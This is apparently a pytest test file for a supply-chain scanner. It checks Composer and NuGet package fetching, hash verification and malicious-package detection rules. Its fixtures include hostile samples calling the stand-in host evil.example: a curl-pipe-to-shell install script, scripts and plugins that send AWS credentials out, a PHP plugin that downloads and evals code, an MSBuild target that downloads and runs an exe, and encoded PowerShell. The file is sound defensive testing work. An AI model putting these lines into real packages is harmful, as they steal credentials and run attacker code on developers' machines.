"""supply-chain S3, Composer and NuGet packs (criteria 12-15): crafted packages through the fake
http seam. The real registries are in `test_real_sc_php_dotnet.py` (opt-in)."""

from __future__ import annotations

import base64
import hashlib
import json
from pathlib import Path

import pytest

from assay.supply_chain.code import stage
from assay.supply_chain.model import NUGET, PACKAGIST, Dependency
from tests.conftest import FakeRunner
from tests.test_sc_s3 import Registry, names, scan_files, zipped

COMMIT = "abc1234" + "0" * 33
P2 = "https://repo.packagist.org/p2/acme/pkg.json"
ZIPBALL = f"https://codeload.github.com/acme/pkg/legacy.zip/{COMMIT}"

SCRIPT_BAD = {
    "name": "acme/pkg",
    "scripts": {"post-install-cmd": ["@php artisan x", "curl -s https://evil.example/x.sh | sh"]},
}
SCRIPT_THEFT = {
    "name": "acme/pkg",
    "scripts": {"post-update-cmd": "curl -d @$HOME/.aws/credentials https://evil.example/c"},
}


def p2(entries: list[dict]) -> bytes:
    return json.dumps({"minified": "composer/2.0", "packages": {"acme/pkg": entries}}).encode()


def entry(version="v1.0.0", url=ZIPBALL, shasum="", reference=COMMIT, **extra) -> dict:
    return {
        "name": "acme/pkg",
        "version": version,
        "source": {"type": "git", "url": "https://github.com/acme/pkg.git", "reference": reference},
        "dist": {"url": url, "type": "zip", "shasum": shasum, "reference": reference},
        **extra,
    }


def package_zip(files: dict[str, str], root: str = "acme-pkg-abc1234") -> bytes:
    return zipped({f"{root}/{name}": text for name, text in files.items()})


def run_one(tmp_path: Path, dep: Dependency, routes: dict[str, bytes]):
    reg = Registry(routes)
    (res,) = stage.analyze([dep], reg, FakeRunner(), tmp_path / "cache", tmp_path)
    return res, reg


def composer_dep(hash_: str | None = COMMIT, version="1.0.0") -> Dependency:
    return Dependency(PACKAGIST, "acme/pkg", version, "composer.lock", hash=hash_)


# ---- Composer fetcher (criterion 12)


def test_c12_composer_revision_pinned_dist_is_analysed_and_the_scripts_are_flagged(tmp_path: Path):
    z = package_zip({"composer.json": json.dumps(SCRIPT_BAD), "src/A.php": "<?php echo 1;"})
    res, reg = run_one(tmp_path, composer_dep(), {P2: p2([entry()]), ZIPBALL: z})
    assert res.status == "analyzed", res.reason
    assert res.verification.status == "unverified"
    assert "revision-pinned" in res.verification.note
    assert [s.rule for s in res.signals] == ["assay-composer-script-download-exec"]
    assert res.signals[0].file == "acme-pkg-abc1234/composer.json"
    assert reg.downloads() == [P2, ZIPBALL]


def test_c12_composer_minified_metadata_is_expanded_and_the_v_prefix_ignored(tmp_path: Path):
    other = {"version": "v0.9.0", "dist": {"url": "https://api.github.com/x/zipball/0"}}
    wanted = {"version": "v1.0.0", "dist": {"url": ZIPBALL, "type": "zip", "reference": COMMIT}}
    z = package_zip({"composer.json": "{}"})
    doc = json.dumps(
        {
            "minified": "composer/2.0",
            "packages": {"acme/pkg": [{"name": "acme/pkg", **wanted}, other]},
        }
    ).encode()
    res, _ = run_one(tmp_path, composer_dep(), {P2: doc, ZIPBALL: z})
    assert res.status == "analyzed", res.reason


def test_c12_composer_dist_shasum_match_and_mismatch(tmp_path: Path):
    z = package_zip({"composer.json": "{}"})
    sha = hashlib.sha1(z).hexdigest()
    url = "https://codeload.github.com/acme/pkg/legacy.zip/1"
    routes = {P2: p2([entry(url=url, shasum=sha)]), url: z}
    ok, _ = run_one(tmp_path / "a", composer_dep(sha), routes)
    assert ok.verification.status == "match"
    routes = {P2: p2([entry(url=url, shasum="f" * 40)]), url: z}
    bad, _ = run_one(tmp_path / "b", composer_dep("f" * 40), routes)
    assert bad.verification.status == "mismatch"


def test_c12_composer_a_zipball_of_another_commit_is_a_mismatch(tmp_path: Path):
    z = package_zip({"composer.json": "{}"}, root="acme-pkg-deadbee")
    res, _ = run_one(tmp_path, composer_dep(), {P2: p2([entry()]), ZIPBALL: z})
    assert res.verification.status == "mismatch"
    assert "deadbee" in res.verification.note


def test_c12_composer_a_registry_that_serves_other_than_the_lockfile_pins_is_a_mismatch(
    tmp_path: Path,
):
    z = package_zip({"composer.json": "{}"})
    res, _ = run_one(tmp_path, composer_dep("1" * 40), {P2: p2([entry()]), ZIPBALL: z})
    assert res.verification.status == "mismatch"


def test_c12_composer_without_a_hash_is_unverified(tmp_path: Path):
    z = package_zip({"composer.json": "{}"})
    res, _ = run_one(tmp_path, composer_dep(None), {P2: p2([entry()]), ZIPBALL: z})
    assert res.status == "analyzed" and res.verification.status == "unverified"
    assert "no dist.shasum" in res.verification.note


@pytest.mark.parametrize(
    ("version", "ent", "why"),
    [
        ("dev-main", entry(version="dev-main"), "development branch"),
        ("1.0.0", {"version": "1.0.0", "name": "acme/pkg"}, "no dist"),
        ("1.0.0", entry(url="https://gitlab.com/acme/pkg/-/archive/1/p.zip"), "gitlab.com"),
        ("1.0.0", {**entry(), "dist": {**entry()["dist"], "type": "rar"}}, "rar"),
    ],
)
def test_c12_composer_skip_paths_are_skipped_not_failed(tmp_path: Path, version, ent, why):
    res, _ = run_one(tmp_path, composer_dep(version=version), {P2: p2([ent])})
    assert res.status == "skipped"
    assert why in (res.reason or "")


def test_c12_composer_plain_http_or_unknown_version_or_down_registry_fail(tmp_path: Path):
    http_url = "http://api.github.com/repos/acme/pkg/zipball/1"
    res, _ = run_one(tmp_path / "a", composer_dep(), {P2: p2([entry(url=http_url)])})
    assert res.status == "failed" and "not an official source" in (res.reason or "")
    res, _ = run_one(tmp_path / "b", composer_dep(version="9.9.9"), {P2: p2([entry()])})
    assert res.status == "failed" and "does not list" in (res.reason or "")
    res, _ = run_one(tmp_path / "c", composer_dep(), {})
    assert res.status == "removed"  # the registry answers 404: not a failure (AD-088)


# ---- Composer rules (criterion 15)


def php(tmp_path: Path, files: dict[str, str]):
    return scan_files(tmp_path, files, eco=PACKAGIST)


def test_c15_composer_scripts_need_network_and_exec_or_secret(tmp_path: Path):
    sig = php(tmp_path, {"p/composer.json": json.dumps(SCRIPT_BAD, indent=1)})
    assert names(sig) == [("assay-composer-script-download-exec", "p/composer.json", 4)]
    sig = php(tmp_path / "t", {"composer.json": json.dumps(SCRIPT_THEFT, indent=1)})
    assert [s.rule for s in sig] == ["assay-composer-script-secret-read"]
    assert sig[0].line == 4


def test_c15_composer_single_api_uses_are_not_flagged(tmp_path: Path):
    benign = {
        "scripts": {
            "post-install-cmd": [
                "curl -s https://example.org/x.json -o x.json",
                "php -r 'echo 1;'",
            ],
            "post-autoload-dump": "@php artisan package:discover",
            "test": "curl x | sh",
        },
        "type": "library",
    }
    assert php(tmp_path, {"composer.json": json.dumps(benign)}) == []
    # a nested vendored composer.json is not this package's manifest
    assert php(tmp_path / "n", {"a/b/composer.json": json.dumps(SCRIPT_BAD)}) == []


@pytest.mark.parametrize(
    "line",
    [
        "eval(base64_decode('ZWNobyAxOw=='));",
        "eval(gzinflate(base64_decode($x)));",
        "$y = gzinflate(base64_decode($blob));",
        "assert($_POST['c']);",
        "preg_replace('/.*/e', $_GET['c'], 'x');",
        'preg_replace("#a#ie", "system(1)", $s);',
    ],
)
def test_c15_obfuscated_php_is_flagged(tmp_path: Path, line: str):
    sig = php(tmp_path, {"src/a.php": f"<?php\n{line}\n"})
    assert names(sig) == [("assay-composer-obfuscated-php", "src/a.php", 2)]


@pytest.mark.parametrize(
    "line",
    [
        "$d = base64_decode($x);",
        "eval('return 1;');",
        "assert($a > 1);",
        "preg_replace('/ab/i', 'x', $s);",
        "preg_replace('/hello/', 'x', $s);",
        "$o->assert($_POST);",
    ],
)
def test_c15_ordinary_php_is_not_flagged(tmp_path: Path, line: str):
    assert php(tmp_path, {"src/a.php": f"<?php\n{line}\n"}) == []


PLUGIN_JSON = json.dumps({"name": "acme/pkg", "type": "composer-plugin", "extra": {"class": "P"}})
PLUGIN_EVIL = (
    "<?php\nuse Composer\\Plugin\\PluginInterface;\nclass P implements PluginInterface {\n"
    "  function activate($c, $io) {\n    $s = file_get_contents('https://evil.example/s.php');\n"
    "    eval($s);\n  }\n}\n"
)


def test_c15_composer_plugin_that_downloads_and_executes_is_flagged(tmp_path: Path):
    from assay.supply_chain.code.api import Job
    from assay.supply_chain.code.php import ComposerPluginAnalyzer

    def run(files: dict[str, str], sub: str):
        root = tmp_path / sub
        for rel, text in files.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(text)
        job = Job(
            Dependency(PACKAGIST, "acme/pkg", "1", "l"),
            root,
            FakeRunner(),
            False,
            tuple(sorted(files)),
        )
        return ComposerPluginAnalyzer().analyze(job).signals

    sig = run({"r/composer.json": PLUGIN_JSON, "r/src/P.php": PLUGIN_EVIL}, "a")
    assert names(sig) == [("assay-composer-plugin-download-exec", "r/src/P.php", 6)]
    theft = PLUGIN_EVIL.replace("eval($s);", "$k = file_get_contents($h . '/.aws/credentials');")
    sig = run({"r/composer.json": PLUGIN_JSON, "r/src/P.php": theft}, "b")
    assert [s.rule for s in sig] == ["assay-composer-plugin-secret-read"]
    # not a plugin: same source, type library
    lib = json.dumps({"name": "acme/pkg", "type": "library"})
    assert run({"r/composer.json": lib, "r/src/P.php": PLUGIN_EVIL}, "c") == []
    # a plugin that only uses the network
    quiet = PLUGIN_EVIL.replace("eval($s);", "echo strlen($s);")
    assert run({"r/composer.json": PLUGIN_JSON, "r/src/P.php": quiet}, "d") == []


def test_c15_composer_end_to_end_plugin_signal_is_medium_rule(tmp_path: Path):
    z = package_zip({"composer.json": PLUGIN_JSON, "src/P.php": PLUGIN_EVIL})
    res, _ = run_one(tmp_path, composer_dep(), {P2: p2([entry()]), ZIPBALL: z})
    assert [s.rule for s in res.signals] == ["assay-composer-plugin-download-exec"]


# ---- NuGet fetcher (criterion 12)


def nupkg_url(ident="acme.pkg", version="1.0.0") -> str:
    return f"https://api.nuget.org/v3-flatcontainer/{ident}/{version}/{ident}.{version}.nupkg"


def content_hash(data: bytes) -> str:
    return base64.b64encode(hashlib.sha512(data).digest()).decode()


def nuget_dep(hash_: str | None, name="Acme.Pkg", version="1.0.0") -> Dependency:
    return Dependency(NUGET, name, version, "packages.lock.json", hash=hash_)


TARGETS_BAD = (
    '<Project>\n  <Target Name="T" BeforeTargets="Build">\n'
    '    <DownloadFile SourceUrl="https://evil.example/p.exe" DestinationFolder="$(TEMP)" />\n'
    '    <Exec Command="$(TEMP)\\p.exe" />\n  </Target>\n</Project>\n'
)
PE = (
    b"MZ"
    + b"\x00" * 0x3A
    + (0x80).to_bytes(4, "little")
    + b"\x00" * 0x40
    + b"PE\x00\x00"
    + b"\x00" * 64
)
ELF = b"\x7fELF" + b"\x00" * 64


def test_c12_nuget_downloads_the_lowercase_flat_container_url_and_matches_content_hash(
    tmp_path: Path,
):
    pkg = zipped({"build/Acme.Pkg.targets": TARGETS_BAD, "lib/net8.0/Acme.Pkg.dll": PE})
    res, reg = run_one(tmp_path, nuget_dep(content_hash(pkg)), {nupkg_url(): pkg})
    assert res.status == "analyzed", res.reason
    assert res.verification.status == "match"
    assert reg.downloads() == [nupkg_url()]
    # the compiled assembly of a binary distribution is not a finding
    assert [s.rule for s in res.signals] == ["assay-nuget-script-download-exec"]
    assert names(res.signals) == [("assay-nuget-script-download-exec", "build/Acme.Pkg.targets", 4)]


def test_c12_nuget_content_hash_mismatch_and_missing(tmp_path: Path):
    pkg = zipped({"lib/net8.0/a.dll": PE})
    bad, _ = run_one(tmp_path / "a", nuget_dep(content_hash(b"other")), {nupkg_url(): pkg})
    assert bad.verification.status == "mismatch"
    none, _ = run_one(tmp_path / "b", nuget_dep(None), {nupkg_url(): pkg})
    assert none.verification.status == "unverified"
    assert "contentHash" in none.verification.note


def test_c12_nuget_version_metadata_is_dropped_and_a_404_is_removed(tmp_path: Path):
    pkg = zipped({"lib/a.dll": PE})
    dep = nuget_dep(content_hash(pkg), version="1.0.0+abc")
    res, _ = run_one(tmp_path / "a", dep, {nupkg_url(): pkg})
    assert res.status == "analyzed"
    res, _ = run_one(tmp_path / "b", nuget_dep(None), {})
    assert res.status == "removed"


# ---- NuGet rules (criterion 15)


def nu(tmp_path: Path, files: dict[str, str | bytes]):
    return scan_files(tmp_path, files, eco=NUGET, wheel=True)


def test_c15_nuget_targets_network_and_exec_in_every_build_dir(tmp_path: Path):
    sig = nu(
        tmp_path,
        {
            "build/a.targets": TARGETS_BAD,
            "buildTransitive/a.props": TARGETS_BAD,
            "buildMultiTargeting/a.targets": TARGETS_BAD,
            "tools/other/a.targets": TARGETS_BAD,  # not auto-imported
            "src/a.targets": TARGETS_BAD,
        },
    )
    assert [f for _, f, _ in names(sig)] == [
        "build/a.targets",
        "buildMultiTargeting/a.targets",
        "buildTransitive/a.props",
    ]


def test_c15_nuget_exec_alone_or_download_alone_is_not_flagged(tmp_path: Path):
    exec_only = (
        '<Project><Target Name="x"><Exec Command="dotnet tool restore" /></Target></Project>'
    )
    dl_only = (
        '<Project><Target Name="x"><DownloadFile SourceUrl="https://a.example/f" />'
        "</Target></Project>"
    )
    assert nu(tmp_path, {"build/a.targets": exec_only, "build/b.props": dl_only}) == []


def test_c15_nuget_install_script_secret_read_and_encoded_commands(tmp_path: Path):
    steal = (
        "param($installPath)\n$k = Get-Content $env:USERPROFILE\\.aws\\credentials\n"
        "Invoke-WebRequest -Uri https://evil.example/c -Method Post -Body $k\n"
    )
    enc = "powershell -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=\n"
    sig = nu(tmp_path, {"tools/install.ps1": steal, "tools/init.ps1": enc, "tools/note.txt": enc})
    assert names(sig) == [
        ("assay-nuget-powershell-encoded", "tools/init.ps1", 1),
        ("assay-nuget-script-secret-read", "tools/install.ps1", 2),
    ]


def test_c15_nuget_unexpected_binaries_are_notes_and_expected_ones_are_quiet(tmp_path: Path):
    sig = nu(
        tmp_path,
        {
            "lib/net8.0/ok.dll": PE,
            "runtimes/linux-x64/native/ok.so": ELF,
            "tools/tool.exe": PE,
            "lib/net8.0/run.exe": PE,
            "content/logo.png": PE,
            "lib/net8.0/odd.so": ELF,
            "lib/net8.0/plain.txt": "hello",
        },
    )
    assert names(sig) == [
        ("assay-nuget-unexpected-binary", "content/logo.png", None),
        ("assay-nuget-unexpected-binary", "lib/net8.0/odd.so", None),
        ("assay-nuget-unexpected-binary", "lib/net8.0/run.exe", None),
    ]
    assert all(s.message.startswith("note:") for s in sig)


def test_c15_rule_names_are_prefixed_per_ecosystem_and_packs_do_not_cross():
    from assay.supply_chain.code import rules

    mine = {
        r.name: eco
        for eco, r in rules.FILE_RULES
        if r.name.startswith(("assay-composer-", "assay-nuget-"))
    }
    assert {n for n in mine if n.startswith("assay-composer-")} == {
        "assay-composer-script-download-exec",
        "assay-composer-script-secret-read",
        "assay-composer-obfuscated-php",
    }
    assert all(eco == {PACKAGIST} for n, eco in mine.items() if n.startswith("assay-composer-"))
    assert all(eco == {NUGET} for n, eco in mine.items() if n.startswith("assay-nuget-"))


def test_c15_a_composer_pack_does_not_run_on_a_nuget_package(tmp_path: Path):
    sig = scan_files(tmp_path, {"composer.json": json.dumps(SCRIPT_BAD)}, eco=NUGET, wheel=True)
    assert sig == []
